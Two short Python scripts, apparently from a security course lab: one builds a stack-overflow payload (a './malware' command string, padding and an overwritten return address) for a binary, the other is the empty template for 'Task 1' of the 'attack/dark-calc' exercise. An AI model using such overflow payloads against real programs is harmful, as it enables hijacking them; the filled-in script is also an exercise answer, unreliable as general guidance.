
#!/usr/bin/env python3
import sys

payload = (
    b"./malware #"
    + b"A" * 13
    + (0x401a6b).to_bytes(8, byteorder="little")
)

sys.stdout.buffer.write(payload)
#!/usr/bin/env python3
"""Task 1: build the payload for attack/dark-calc.

TODO: replace the empty payload with the bytes required by the lab.
"""
import sys

payload = b""

sys.stdout.buffer.write(payload)
